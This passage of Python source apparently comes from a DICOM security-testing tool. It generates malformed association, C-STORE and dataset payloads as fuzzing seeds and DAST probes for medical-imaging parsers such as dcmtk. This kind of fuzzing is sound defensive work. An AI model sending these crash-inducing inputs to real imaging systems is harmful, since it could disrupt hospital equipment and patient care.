        yield cls.dcmtk_ybr_afl_saved_crash()
        yield from cls.verified_20260728_afl_findings()
        yield cls.dcmtk_shared_functional_groups_path_vr()
        yield cls.dcmtk_ybr_undersized_rows_overflow()


# =============================================================================
# Protocol Seed Generator - emit varied PDU payloads for an AFL/AFLNet corpus
# =============================================================================

class ProtocolSeedGenerator:
    """
    Emit varied A-ASSOCIATE-RQ / C-STORE-RQ payloads.

    This is a seed generator, not a fuzzer: it produces a finite set of
    payloads with no coverage feedback. Use it to seed an AFL++/AFLNet
    corpus (grey-box) or as one-shot black-box DAST probes. The actual
    mutation loop belongs to AFL++/AFLNet.

    Example:
        for result in ProtocolSeedGenerator.fuzz_association(count=100):
            deliver.send_pdu(target, result.payload)
    """

    @staticmethod
    def fuzz_association(count: int = 100) -> Generator[AttackResult, None, None]:
        """Yield fuzzed A-ASSOCIATE-RQ payloads."""
        for i in range(count):
            try:
                pdu_bytes = raw(fuzz(DICOM() / A_ASSOCIATE_RQ()))
                mutation = 'scapy_fuzz'

                yield AttackResult(
                    name=f'fuzz_assoc_{i}',
                    category='fuzzer',
                    payload=pdu_bytes,
                    description=f'Fuzzed A-ASSOCIATE-RQ #{i}',
                    expected_behavior='Target should handle gracefully',
                    metadata={'mutation': mutation},
                )
            except Exception as e:
                yield AttackResult(
                    name=f'fuzz_assoc_{i}',
                    category='fuzzer',
                    payload=b'',
                    description=f'Generation error: {e}',
                    expected_behavior='N/A',
                    verdict=AttackVerdict.TOOL_ERROR,
                    metadata={'error': str(e)},
                )

    @staticmethod
    def fuzz_cstore(sop_class_uid: str = None,
                    count: int = 100) -> Generator[AttackResult, None, None]:
        """Yield complete DUL streams carrying malformed C-STORE commands."""
        sop_class = sop_class_uid or CT_IMAGE_STORAGE_SOP_CLASS_UID

        for i in range(count):
            try:
                sop_instance = f'1.2.3.{i}'
                cmd = C_STORE_RQ(
                    affected_sop_class_uid=sop_class,
                    affected_sop_instance_uid=sop_instance,
                    message_id=(i % 0xFFFF) + 1,
                )
                if i % 5 == 0:
                    command_bytes = bytearray(raw(cmd))
                    struct.pack_into(
                        '<I', command_bytes, 8,
                        (0, 10, 0xFFFF, 0xFFFFFFFF)[(i // 5) % 4])
                    mutation = 'group_length'
                elif i % 5 == 1:
                    command_bytes = bytearray(raw(cmd))
                    command_bytes[-1:] = b'X'
                    mutation = 'odd_length_uid'
                elif i % 5 == 2:
                    cmd.command_field = 0xDEAD
                    command_bytes = bytearray(raw(cmd))
                    mutation = 'invalid_command'
                elif i % 5 == 3:
                    cmd.priority = 0xFFFF
                    command_bytes = bytearray(raw(cmd))
                    mutation = 'invalid_priority'
                else:
                    cmd.data_set_type = 0x0101
                    command_bytes = bytearray(raw(cmd))
                    mutation = 'dataset_type_mismatch'

                association = raw(
                    DICOM() / A_ASSOCIATE_RQ(
                        called_ae_title='TARGET',
                        calling_ae_title='C_SCARE',
                        variable_items=[
                            DICOMVariableItem() / DICOMApplicationContext(),
                            build_presentation_context_rq(
                                1, sop_class, [EXPLICIT_VR_LITTLE_ENDIAN_UID]),
                            build_user_information(),
                        ]))
                pdata = raw(DICOM() / P_DATA_TF(pdv_items=[
                    PresentationDataValueItem(
                        context_id=1, data=bytes(command_bytes),
                        is_command=1, is_last=1),
                    PresentationDataValueItem(
                        context_id=1, data=minimal_dataset(),
                        is_command=0, is_last=1),
                ]))
                release = raw(DICOM() / A_RELEASE_RQ())
                steps = [association, pdata, release]

                yield AttackResult(
                    name=f'fuzz_cstore_{i}',
                    category='fuzzer',
                    payload=b''.join(steps),
                    description=f'Fuzzed C-STORE-RQ #{i}',
                    expected_behavior='Target should handle gracefully',
                    metadata={
                        'mutation': mutation,
                        'steps': steps,
                        'coverage_scope': 'cstore-command-and-dataset',
                    },
                )
            except Exception as e:
                yield AttackResult(
                    name=f'fuzz_cstore_{i}',
                    category='fuzzer',
                    payload=b'',
                    description=f'Generation error: {e}',
                    expected_behavior='N/A',
                    verdict=AttackVerdict.TOOL_ERROR,
                    metadata={'error': str(e)},
                )

    @classmethod
    def all(cls, count: int = 10) -> Generator[AttackResult, None, None]:
        """Yield seed payloads from both the association and cstore generators."""
        yield from cls.fuzz_association(count=count)
        yield from cls.fuzz_cstore(count=count)


# Deprecated alias - kept for backward compatibility.
ProtocolFuzzer = ProtocolSeedGenerator


# =============================================================================
# Targeted Seed Generator - pydicom-structure-aware corpus emitter
# =============================================================================

class TargetedSeedGenerator:
    """
    Generate structure-aware seed payloads from a real pydicom dataset.

    Uses pydicom to understand a dataset's structure, then emits targeted
    corruptions of it. Like ProtocolSeedGenerator this is a seed emitter,
    not a fuzzing engine - feed its output to AFL++ as a corpus, or deliver
    it as black-box DAST probes.
    """
    
    def __init__(self, pydicom_dataset):
        """Initialize with pydicom dataset."""
        self.source = pydicom_dataset
    
    def target_vr_parser(self, vr: str) -> Generator[AttackResult, None, None]:
        """Generate attacks targeting specific VR parser."""
        invalid_vrs = ['XX', '\x00\x00', 'ZZ', '!!', '  ']
        
        for tag in self.source.keys():
            elem = self.source[tag]
            if hasattr(elem, 'VR') and elem.VR == vr:
                for invalid_vr in invalid_vrs:
                    c = Corruptor(self.source)
                    c.set_vr(tag, invalid_vr)
                    
                    yield AttackResult(
                        name=f'vr_fuzz_{tag}_{invalid_vr}',
                        category='targeted',
                        payload=c.encode(),
                        description=f'Tag {tag} VR changed from {vr} to {invalid_vr}',
                        expected_behavior='Parser should handle gracefully',
                        metadata={'tag': tag, 'original_vr': vr, 'fuzzed_vr': invalid_vr}
                    )
    
    def target_length_handling(self) -> Generator[AttackResult, None, None]:
        """Generate length-based attacks on each element."""
        lengths = [0, 1, 0xFFFF, 0xFFFFFFFF]
        
        for tag in self.source.keys():
            for length in lengths:
                c = Corruptor(self.source)
                c.set_length(tag, length)
                
                yield AttackResult(
                    name=f'length_fuzz_{tag}_{length:#x}',
                    category='targeted',
                    payload=c.encode(),
                    description=f'Tag {tag} length set to {length:#x}',
                    expected_behavior='Parser should detect length issues',
                    metadata={'tag': tag, 'fuzzed_length': length}
                )
    
    def target_pixel_data(self) -> Generator[AttackResult, None, None]:
        """Generate pixel data attacks if present."""
        if (0x7FE0, 0x0010) not in self.source:
            return
        
        # Corrupt dimensions
        for val in [0, 1, 0xFFFF]:
            c = Corruptor(self.source)
            if (0x0028, 0x0010) in self.source:
                c.set_raw_value((0x0028, 0x0010), struct.pack('<H', val))

            yield AttackResult(
                name=f'pixel_rows_{val}',
                category='targeted',
                payload=c.encode(),
                description=f'Rows set to {val}',
                expected_behavior='Parser should validate dimensions',
                metadata={'rows': val}
            )


# Deprecated alias - kept for backward compatibility.
TargetedFuzzer = TargetedSeedGenerator


# =============================================================================
# Combined Attacks - Dataset + Protocol together
# =============================================================================

class CombinedAttacks:
    """
    Combined attacks that pair a corrupted dataset with C-STORE delivery
    metadata. Pure payload generators — no network I/O.

    Use ``deliver.send_cstore`` to deliver these over the network.
    """

    @staticmethod
    def corrupt_store(dataset_attack: AttackResult,
                      sop_class_uid: str = None,
                      sop_instance_uid: str = '1.2.3.4.5') -> AttackResult:
        """C-STORE payload with corrupted dataset."""
        sop_class = sop_class_uid or CT_IMAGE_STORAGE_SOP_CLASS_UID
        return AttackResult(
            name='corrupt_store',
            category='combined',
            payload=dataset_attack.payload,
            description=f'C-STORE with {dataset_attack.name}',
            expected_behavior='Target should reject corrupt dataset',
            metadata={
                'inner_attack': dataset_attack.name,
                'delivery': 'cstore',
                'sop_class_uid': sop_class,
                'sop_instance_uid': sop_instance_uid,
            },
        )

    @staticmethod
    def zero_length_dataset() -> AttackResult:
        """C-STORE with empty dataset."""
        result = CombinedAttacks.corrupt_store(
            AttackResult(
                name='zero_length',
                category='combined',
                payload=b'',
                description='Empty dataset',
                expected_behavior='Should reject',
            ),
        )
        result.metadata['bug_class'] = 'empty-dataset'
        return result

    @staticmethod
    def bitflip_corruption(dataset: bytes,
                           flip_count: int = 10) -> AttackResult:
        """C-STORE with random bit flips."""
        corrupted = bytearray(dataset)
        for _ in range(min(flip_count, len(corrupted))):
            idx = random.randint(0, len(corrupted) - 1)
            corrupted[idx] ^= random.randint(1, 255)

        return CombinedAttacks.corrupt_store(
            AttackResult(
                name='bitflip',
                category='combined',
                payload=bytes(corrupted),
                description=f'{flip_count} random bit flips',
                expected_behavior='Should handle gracefully',
            ),
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield combined attack payloads."""
        yield cls.zero_length_dataset()
